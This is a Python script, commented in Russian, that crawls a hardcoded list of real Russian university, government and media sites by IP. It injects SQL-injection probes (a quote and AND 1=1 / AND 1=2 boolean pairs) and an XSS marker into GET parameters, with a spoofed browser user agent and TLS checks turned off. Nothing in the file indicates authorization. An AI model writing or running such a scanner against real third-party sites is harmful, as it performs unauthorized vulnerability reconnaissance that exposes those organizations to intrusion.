#!/usr/bin/env python3
"""Поиск SQLi и XSS в GET-параметрах достижимых хостов.

Краулит главную и разделы, собирает ссылки с параметрами, гоняет по каждому
параметру кавычку, булевы пары и XSS-маркер. Только GET, с паузами.

    python3 tools/param_probe.py hse.ru kpfu.ru tsu.ru
"""
import html
import json
import re
import socket
import ssl
import sys
import time
import urllib.parse
from concurrent.futures import ThreadPoolExecutor

TIMEOUT = 10
UA = "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36"

SQL_ERRORS = re.compile(
    r"(SQL syntax|You have an error in your SQL|mysql_fetch|mysqli_|pg_query|PostgreSQL"
    r"|ORA-\d{4,}|SQLite3?::|unclosed quotation mark|quoted string not properly terminated"
    r"|Microsoft OLE DB|ODBC SQL Server|Unknown column|Column count doesn't match"
    r"|Incorrect syntax near|supplied argument is not a valid MySQL)", re.I)

JOIN_RE = re.compile(r'href=["\']([^"\'#]+)["\']', re.I)
XSS_MARK = "jackpt0x"


class Site:
    def __init__(self, host, ip):
        self.host, self.ip = host, ip
        self.ctx = ssl.create_default_context()
        self.ctx.check_hostname = False
        self.ctx.verify_mode = ssl.CERT_NONE

    def get(self, path):
        c = socket.create_connection((self.ip, 443), timeout=TIMEOUT)
        c = self.ctx.wrap_socket(c, server_hostname=self.host)
        c.sendall((f"GET {path} HTTP/1.1\r\nHost: {self.host}\r\nUser-Agent: {UA}\r\n"
                   "Accept: text/html,*/*\r\nConnection: close\r\n\r\n").encode())
        raw = b""
        while True:
            b = c.recv(65536)
            if not b:
                break
            raw += b
        c.close()
        head, _, body = raw.partition(b"\r\n\r\n")
        m = re.match(rb"HTTP/\d\.\d (\d+)", head)
        return (int(m.group(1)) if m else 0), body.decode("utf-8", "replace")

    def with_param(self, path, name, value):
        u = urllib.parse.urlsplit(path)
        q = urllib.parse.parse_qsl(u.query, keep_blank_values=True)
        q = [(k, value if k == name else v) for k, v in q]
        return urllib.parse.urlunsplit((u.scheme, u.netloc, u.path,
                                        urllib.parse.urlencode(q), u.fragment))


def collect(site, limit=25):
    paths = ["/"]
    seen = set()
    for p in ("/news", "/search", "/novosti", "/index.php"):
        paths.append(p)
    for p in paths:
        try:
            st, body = site.get(p)
        except Exception:
            continue
        for href in JOIN_RE.findall(body):
            if len(seen) >= limit:
                break
            absu = urllib.parse.urljoin(f"https://{site.host}{p}", html.unescape(href))
            su = urllib.parse.urlsplit(absu)
            if su.netloc.replace("www.", "") != site.host.replace("www.", ""):
                continue
            if "?" not in absu or "=" not in su.query:
                continue
            key = su.path + "?" + su.query
            if key in seen:
                continue
            param = urllib.parse.parse_qsl(su.query, keep_blank_values=True)[0][0]
            seen.add(key)
            yield su.path + "?" + su.query, param


def probe_param(site, path, param):
    out = []
    try:
        st0, b0 = site.get(path)
    except Exception as e:
        return [f"{path} {param}: базовая ошибка {e}"]
    time.sleep(0.2)

    def step(value, label):
        p = site.with_param(path, param, value)
        try:
            st, b = site.get(p)
        except Exception as e:
            out.append(f"  {label}: {type(e).__name__}")
            return st0, b0
        time.sleep(0.2)
        if SQL_ERRORS.search(b):
            out.append(f"  SQL-ошибка на {label}: {SQL_ERRORS.search(b).group(0)}")
        if st >= 500 and st0 < 500:
            out.append(f"  {st} на {label}")
        return st, b

    step("'", "кавычка")
    q = urllib.parse.parse_qsl(urllib.parse.urlsplit(path).query, keep_blank_values=True)
    orig = q[0][1] if q else ""
    num = re.fullmatch(r"\d+", orig or "")
    base = orig or "1"
    st_a, b_a = step(f"{base} AND 1=1", "AND 1=1")
    st_b, b_b = step(f"{base} AND 1=2", "AND 1=2")
    if num and abs(len(b_a) - len(b_b)) > max(20, len(b_a) * 0.02):
        out.append(f"  булево расхождение: {len(b_a)} vs {len(b_b)}")
    stx, bx = step(f'{base}"<{XSS_MARK}>', "xss")
    if XSS_MARK in bx and f"<{XSS_MARK}>" in bx:
        out.append("  XSS-маркер не экранирован")
    return out if out else []


def run(host, ip):
    site = Site(host, ip)
    res = []
    try:
        links = list(collect(site))
    except Exception as e:
        return host, [f"краул упал: {e}"]
    if not links:
        return host, ["параметров не найдено"]
    for path, param in links[:25]:
        r = probe_param(site, path, param)
        if r:
            res.append(f"{path} [{param}]")
            res.extend(r)
    return host, res


if __name__ == "__main__":
    targets = {
        "tsu.ru": "91.215.43.223", "kpfu.ru": "178.213.240.16", "bstu.ru": "178.248.239.98",
        "hse.ru": "178.248.234.104", "lenobl.ru": "185.65.148.54", "e1.ru": "195.19.220.24",
        "2gis.ru": "91.236.51.50", "pikabu.ru": "185.178.210.201", "ranepa.ru": "185.71.67.123",
    }
    names = sys.argv[1:] or list(targets)
    with ThreadPoolExecutor(4) as ex:
        for host, res in ex.map(lambda h: run(h, targets[h]), names):
            print(f"== {host}")
            for line in res:
                print("  " + line if not line.startswith("  ") else line)
